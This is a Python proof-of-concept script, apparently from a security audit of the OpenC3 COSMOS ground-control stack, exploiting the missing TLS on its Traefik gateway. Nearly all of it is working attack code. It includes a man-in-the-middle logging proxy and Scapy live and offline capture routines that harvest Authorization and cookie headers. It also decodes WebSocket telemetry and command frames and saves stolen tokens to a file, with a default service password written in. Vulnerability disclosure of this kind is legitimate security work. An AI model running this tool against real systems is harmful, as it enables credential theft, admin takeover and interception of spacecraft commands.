#!/usr/bin/env python3
"""
POC-12 (C-16): TLS Disabled → Telemetry / Command / Auth Plaintext Capture
POC-12 (C-16): TLS 未啟用 → 遙測/指令/認證明文擷取

Target: openc3-traefik (127.0.0.1:2900 HTTP) — default traefik.yaml has
        no TLS block, no HTTPS entrypoint. All REST + ActionCable/AnyCable
        WebSocket traffic between browsers (analysts, ScriptRunner) and
        the Rails APIs crosses the wire in clear text.

MITRE ATT&CK:
  T1040     (Network Sniffing)
  T1557     (Adversary-in-the-Middle)
  T1550.001 (Use Alternate Authentication Material: Application Access Token)
  T1005     (Data from Local System)
  T1110.003 (Password Spraying) — auth token replay
SPARTA v3.1:
  REC-0001  (Gather Spacecraft Comms Info)
  REC-0005.03 (Monitor for Telemetry)
  EXF-0006   (Modify Telemetry via MITM) — if PoC extended to active
  IA-0008    (Rogue Operator Terminal via stolen token)

Background
----------
`openc3-traefik/traefik.yaml` (the file the default compose uses) binds
ONLY `web: :2900` with no TLS options. There are three alternative
YAMLs shipped but all are commented out:
   - traefik-ssl.yaml         (custom cert + 2943 HTTPS)
   - traefik-letsencrypt.yaml (ACME)
   - traefik-allow-http.yaml  (explicit HTTP — relaxes CSP)

Consequences:
  * Every bearer-token authenticated request carries the token in a
    plaintext HTTP header: `Authorization: <OPENC3_SERVICE_PASSWORD>`
    (or `OPENC3-AUTHORIZATION`). A single captured packet = full
    admin takeover. No rotation, no expiry.
  * Live telemetry streams over `ws://127.0.0.1:2900/openc3-api/cable`
    carry CCSDS packets un-obfuscated.
  * Commands sent from CmdSender traverse the same ws:// cable.
  * Session cookies, CSRF tokens, ActiveStorage blob URLs, password
    reset links — all recoverable from pcap.

This PoC uses THREE sniff strategies, pick whichever your environment
allows:

  Strategy 1 — Python socket on loopback (no root on macOS)
      Tunnel through a local HTTP proxy listener that forwards to
      Traefik. You point your browser/client at our proxy and watch
      the stream in real time.

  Strategy 2 — Scapy raw packet capture (needs root / pkt-capture cap)
      Sniff lo0 / docker0 / any interface where Traefik traffic flows.
      Parses HTTP requests and logs Authorization / Cookie headers.
      Decodes WebSocket framing for opcode 1/2 payloads.

  Strategy 3 — Offline pcap analysis (no root)
      Accepts a tcpdump pcap produced by someone who did have capture
      privilege. Same parser logic as Strategy 2.

Usage
-----
  # Strategy 1 — proxy mode (mitm-lite, no root)
  python3 poc_12_tls_plaintext_sniff.py --mode proxy \\
      --listen 127.0.0.1:2950 --upstream 127.0.0.1:2900
  # Then point browser at http://127.0.0.1:2950

  # Strategy 2 — live sniff (needs sudo on Linux, Npcap on Windows)
  sudo python3 poc_12_tls_plaintext_sniff.py --mode sniff \\
      --iface lo0 --duration 60

  # Strategy 3 — pcap offline
  python3 poc_12_tls_plaintext_sniff.py --mode pcap \\
      --pcap-file /tmp/cosmos.pcap

  # Generate sample traffic for demo (runs in parallel terminal)
  python3 poc_12_tls_plaintext_sniff.py --mode generate-traffic \\
      --target http://127.0.0.1:2900 \\
      --service-password openc3service

Extracted artefacts land in ./poc_results/poc12_captures/ :
   - http_requests.jsonl    (each line: method, path, headers, body_peek)
   - ws_frames.jsonl        (each line: direction, opcode, hex_preview)
   - auth_tokens.txt        (one unique token per line)
"""

import argparse
import base64
import json
import os
import re
import socket
import struct
import sys
import threading
import time
from datetime import datetime
from pathlib import Path


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    evidence_log.append(line)


# ---------------------------------------------------------------------------
# HTTP / WebSocket parsers
# ---------------------------------------------------------------------------

HTTP_REQ_RE = re.compile(rb"^([A-Z]{3,7}) ([^ ]+) HTTP/1\.[01]\r\n")
WS_GUID = b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

AUTH_HEADERS = (b"authorization", b"openc3-authorization", b"cookie",
                b"x-csrf-token", b"sec-websocket-key")


def parse_http_block(buf: bytes):
    m = HTTP_REQ_RE.match(buf)
    if not m:
        # maybe it's a response
        if buf.startswith(b"HTTP/1."):
            hdr_end = buf.find(b"\r\n\r\n")
            if hdr_end == -1:
                return None
            return {"kind": "response", "head": buf[:hdr_end].decode(
                "latin-1", "replace")}
        return None
    method = m.group(1).decode()
    path = m.group(2).decode("latin-1", "replace")
    hdr_end = buf.find(b"\r\n\r\n")
    if hdr_end == -1:
        return None
    header_block = buf[m.end():hdr_end]
    body_peek = buf[hdr_end + 4:hdr_end + 4 + 200]
    headers = {}
    interesting = {}
    for line in header_block.split(b"\r\n"):
        if b":" not in line:
            continue
        k, _, v = line.partition(b":")
        k_low = k.strip().lower()
        v_s = v.strip().decode("latin-1", "replace")
        headers[k.strip().decode("latin-1", "replace")] = v_s
        if k_low in AUTH_HEADERS:
            interesting[k_low.decode()] = v_s
    return {"kind": "request", "method": method, "path": path,
            "headers": headers, "interesting": interesting,
            "body_peek": body_peek.decode("latin-1", "replace")}


def parse_ws_frame(buf: bytes, offset: int = 0):
    """Minimal RFC6455 frame parser; returns (info, consumed_bytes) or
    (None, 0) if incomplete."""
    if len(buf) - offset < 2:
        return None, 0
    b0, b1 = buf[offset], buf[offset + 1]
    fin = (b0 >> 7) & 1
    opcode = b0 & 0x0F
    masked = (b1 >> 7) & 1
    plen = b1 & 0x7F
    pos = offset + 2
    if plen == 126:
        if len(buf) - pos < 2:
            return None, 0
        (plen,) = struct.unpack(">H", buf[pos:pos + 2])
        pos += 2
    elif plen == 127:
        if len(buf) - pos < 8:
            return None, 0
        (plen,) = struct.unpack(">Q", buf[pos:pos + 8])
        pos += 8
    mask = b""
    if masked:
        if len(buf) - pos < 4:
            return None, 0
        mask = buf[pos:pos + 4]
        pos += 4
    if len(buf) - pos < plen:
        return None, 0
    payload = buf[pos:pos + plen]
    if masked:
        payload = bytes(payload[i] ^ mask[i % 4] for i in range(len(payload)))
    consumed = pos + plen - offset
    info = {"fin": fin, "opcode": opcode, "masked": bool(masked),
            "len": plen,
            "hex_preview": payload[:64].hex(),
            "text_preview": payload[:256].decode("utf-8", "replace")
            if opcode in (1,) else None}
    return info, consumed


# ---------------------------------------------------------------------------
# Strategy 1 — in-process proxy that logs every byte
# ---------------------------------------------------------------------------

class SniffProxy:
    def __init__(self, listen_host, listen_port, up_host, up_port,
                 out_dir: Path, evidence_log):
        self.addr = (listen_host, listen_port)
        self.up = (up_host, up_port)
        self.out_dir = out_dir
        self.evidence_log = evidence_log
        self.http_f = open(out_dir / "http_requests.jsonl", "ab", buffering=0)
        self.ws_f = open(out_dir / "ws_frames.jsonl", "ab", buffering=0)
        self.auth_f = open(out_dir / "auth_tokens.txt", "ab", buffering=0)
        self.seen_tokens = set()

    def record_http(self, direction, parsed):
        if not parsed:
            return
        rec = {"direction": direction, **parsed,
               "ts": datetime.now().isoformat()}
        try:
            self.http_f.write((json.dumps(rec, default=str) + "\n").encode())
        except Exception:
            pass
        for k, v in (parsed.get("interesting") or {}).items():
            if k in ("authorization", "openc3-authorization",
                     "cookie") and v and v not in self.seen_tokens:
                self.seen_tokens.add(v)
                self.auth_f.write((f"{datetime.now().isoformat()} "
                                   f"{k}: {v}\n").encode())
                log(f"[CRED] {k}: {v[:60]}...", self.evidence_log)

    def record_ws(self, direction, info):
        rec = {"direction": direction, **info,
               "ts": datetime.now().isoformat()}
        self.ws_f.write((json.dumps(rec) + "\n").encode())
        if info.get("text_preview"):
            preview = info["text_preview"][:120]
            log(f"[WS {direction}] op={info['opcode']} "
                f"len={info['len']} {preview!r}", self.evidence_log)

    def _pipe(self, a, b, direction):
        buf = b""
        ws_mode = False
        try:
            while True:
                data = a.recv(65536)
                if not data:
                    break
                b.sendall(data)
                buf += data
                if not ws_mode:
                    end = buf.find(b"\r\n\r\n")
                    while end != -1:
                        block = buf[:end + 4]
                        parsed = parse_http_block(block)
                        if parsed:
                            self.record_http(direction, parsed)
                            if (parsed.get("kind") == "response"
                                    and b"101 Switching Protocols"
                                    in block.split(b"\r\n")[0]):
                                ws_mode = True
                            if (parsed.get("kind") == "request"
                                    and parsed["headers"]
                                    .get("Upgrade", "").lower() == "websocket"):
                                pass
                        buf = buf[end + 4:]
                        end = buf.find(b"\r\n\r\n") if not ws_mode else -1
                if ws_mode:
                    offset = 0
                    while offset < len(buf):
                        info, consumed = parse_ws_frame(buf, offset)
                        if info is None:
                            break
                        self.record_ws(direction, info)
                        offset += consumed
                    buf = buf[offset:]
        except OSError:
            pass
        finally:
            try: a.close()
            except Exception: pass
            try: b.close()
            except Exception: pass

    def handle(self, client):
        try:
            upstream = socket.create_connection(self.up, timeout=5)
        except OSError as e:
            log(f"[!] upstream conn failed: {e}", self.evidence_log)
            client.close()
            return
        threading.Thread(target=self._pipe,
                         args=(client, upstream, "C->S"),
                         daemon=True).start()
        threading.Thread(target=self._pipe,
                         args=(upstream, client, "S->C"),
                         daemon=True).start()

    def serve(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(self.addr)
        srv.listen(32)
        log(f"[+] proxy listening on {self.addr[0]}:{self.addr[1]} -> "
            f"{self.up[0]}:{self.up[1]}", self.evidence_log)
        log(f"    point your browser / scripts at "
            f"http://{self.addr[0]}:{self.addr[1]}/", self.evidence_log)
        log(f"[+] artefacts -> {self.out_dir}", self.evidence_log)
        try:
            while True:
                c, peer = srv.accept()
                threading.Thread(target=self.handle, args=(c,),
                                 daemon=True).start()
        except KeyboardInterrupt:
            log("\n[+] proxy stopped by user", self.evidence_log)


# ---------------------------------------------------------------------------
# Strategy 2 — live packet sniff via scapy (optional)
# ---------------------------------------------------------------------------

def mode_sniff(iface, duration, port, out_dir, evidence_log):
    try:
        from scapy.all import sniff, TCP, Raw, IP, IPv6
    except ImportError:
        log("[!] scapy not installed; `pip install scapy` and retry",
            evidence_log)
        return
    log(f"[+] scapy sniff iface={iface} duration={duration}s port={port}",
        evidence_log)
    flows = {}
    http_f = open(out_dir / "http_requests.jsonl", "ab", buffering=0)
    auth_f = open(out_dir / "auth_tokens.txt", "ab", buffering=0)
    seen = set()

    def cb(pkt):
        if not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
            return
        if port not in (pkt[TCP].sport, pkt[TCP].dport):
            return
        src = pkt[IP].src if pkt.haslayer(IP) else pkt[IPv6].src
        dst = pkt[IP].dst if pkt.haslayer(IP) else pkt[IPv6].dst
        key = f"{src}:{pkt[TCP].sport}->{dst}:{pkt[TCP].dport}"
        buf = flows.setdefault(key, b"") + bytes(pkt[Raw].load)
        flows[key] = buf
        end = buf.find(b"\r\n\r\n")
        if end == -1:
            return
        parsed = parse_http_block(buf[:end + 4])
        flows[key] = buf[end + 4:]
        if not parsed:
            return
        rec = {"flow": key, **parsed, "ts": datetime.now().isoformat()}
        http_f.write((json.dumps(rec, default=str) + "\n").encode())
        for k, v in (parsed.get("interesting") or {}).items():
            if k in ("authorization", "openc3-authorization") and v not in seen:
                seen.add(v)
                auth_f.write((f"{datetime.now().isoformat()} "
                              f"{key} {k}: {v}\n").encode())
                log(f"[CRED] {key} {k}: {v[:60]}", evidence_log)

    sniff(iface=iface, timeout=duration, prn=cb,
          filter=f"tcp port {port}", store=False)
    log(f"[+] capture complete — see {out_dir}", evidence_log)


# ---------------------------------------------------------------------------
# Strategy 3 — offline pcap
# ---------------------------------------------------------------------------

def mode_pcap(pcap_path, port, out_dir, evidence_log):
    try:
        from scapy.all import rdpcap, TCP, Raw, IP, IPv6
    except ImportError:
        log("[!] scapy not installed; `pip install scapy`", evidence_log)
        return
    log(f"[+] reading {pcap_path}", evidence_log)
    pkts = rdpcap(pcap_path)
    flows = {}
    http_f = open(out_dir / "http_requests.jsonl", "ab", buffering=0)
    auth_f = open(out_dir / "auth_tokens.txt", "ab", buffering=0)
    seen = set()
    for pkt in pkts:
        if not (pkt.haslayer(TCP) and pkt.haslayer(Raw)):
            continue
        if port not in (pkt[TCP].sport, pkt[TCP].dport):
            continue
        src = pkt[IP].src if pkt.haslayer(IP) else pkt[IPv6].src
        dst = pkt[IP].dst if pkt.haslayer(IP) else pkt[IPv6].dst
        key = f"{src}:{pkt[TCP].sport}->{dst}:{pkt[TCP].dport}"
        buf = flows.get(key, b"") + bytes(pkt[Raw].load)
        end = buf.find(b"\r\n\r\n")
        if end == -1:
            flows[key] = buf
            continue
        parsed = parse_http_block(buf[:end + 4])
        flows[key] = buf[end + 4:]
        if not parsed:
            continue
        rec = {"flow": key, **parsed, "ts": datetime.now().isoformat()}
        http_f.write((json.dumps(rec, default=str) + "\n").encode())
        for k, v in (parsed.get("interesting") or {}).items():
            if k in ("authorization", "openc3-authorization") and v not in seen:
                seen.add(v)
                auth_f.write((f"{key} {k}: {v}\n").encode())
                log(f"[CRED] {key} {k}: {v[:60]}", evidence_log)
    log(f"[+] {len(seen)} unique auth tokens recovered", evidence_log)


# ---------------------------------------------------------------------------
# Demo traffic generator — optional, so reviewers can see something
# ---------------------------------------------------------------------------

def mode_generate_traffic(target, password, evidence_log):
    try:
        import requests
    except ImportError:
        log("[!] pip install requests", evidence_log)
        return
    hdr = {"Authorization": password, "OPENC3-AUTHORIZATION": password}
    endpoints = ["/openc3-api/plugins?scope=DEFAULT",
                 "/openc3-api/targets?scope=DEFAULT",
                 "/openc3-api/microservices?scope=DEFAULT",
                 "/script-api/scripts?scope=DEFAULT"]
    for _ in range(3):
        for ep in endpoints:
            try:
                r = requests.get(target.rstrip("/") + ep, headers=hdr,
                                 timeout=3, verify=False)
                log(f"[gen] GET {ep} -> {r.status_code}", evidence_log)
            except Exception as e:
                log(f"[gen] {ep} err: {e}", evidence_log)
        time.sleep(1)


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        description="POC-12 — TLS-off plaintext sniff (C-16)")
    ap.add_argument("--mode",
                    choices=["proxy", "sniff", "pcap", "generate-traffic"],
                    default="proxy")
    ap.add_argument("--listen", default="127.0.0.1:2950",
                    help="proxy mode: host:port to listen on")
    ap.add_argument("--upstream", default="127.0.0.1:2900",
                    help="proxy mode: real Traefik endpoint")
    ap.add_argument("--iface", default="lo0",
                    help="sniff mode: interface name")
    ap.add_argument("--duration", type=int, default=60,
                    help="sniff mode: seconds")
    ap.add_argument("--port", type=int, default=2900,
                    help="sniff/pcap port filter")
    ap.add_argument("--pcap-file", help="pcap mode: path to .pcap file")
    ap.add_argument("--target", default="http://127.0.0.1:2900")
    ap.add_argument("--service-password", default="openc3service")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    out_dir = Path(args.output_dir) / "poc12_captures"
    out_dir.mkdir(parents=True, exist_ok=True)
    evidence_log = []

    log("POC-12 (C-16) — TLS-off plaintext capture", evidence_log)
    log(f"mode={args.mode}  artefacts={out_dir}", evidence_log)

    if args.mode == "proxy":
        h, p = args.listen.split(":")
        uh, up = args.upstream.split(":")
        SniffProxy(h, int(p), uh, int(up), out_dir, evidence_log).serve()
    elif args.mode == "sniff":
        mode_sniff(args.iface, args.duration, args.port, out_dir,
                   evidence_log)
    elif args.mode == "pcap":
        if not args.pcap_file:
            log("[!] --pcap-file required", evidence_log)
            sys.exit(2)
        mode_pcap(args.pcap_file, args.port, out_dir, evidence_log)
    elif args.mode == "generate-traffic":
        mode_generate_traffic(args.target, args.service_password,
                              evidence_log)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    evidence = {
        "poc_id": "POC-12", "finding_id": "C-16",
        "name": "TLS-off plaintext capture",
        "mitre": ["T1040", "T1557", "T1550.001", "T1005"],
        "sparta": ["REC-0001", "REC-0005.03", "IA-0008"],
        "started": datetime.now().isoformat(),
        "mode": args.mode, "out_dir": str(out_dir),
        "log": evidence_log,
    }
    out = Path(args.output_dir) / f"poc_12_result_{ts}.json"
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
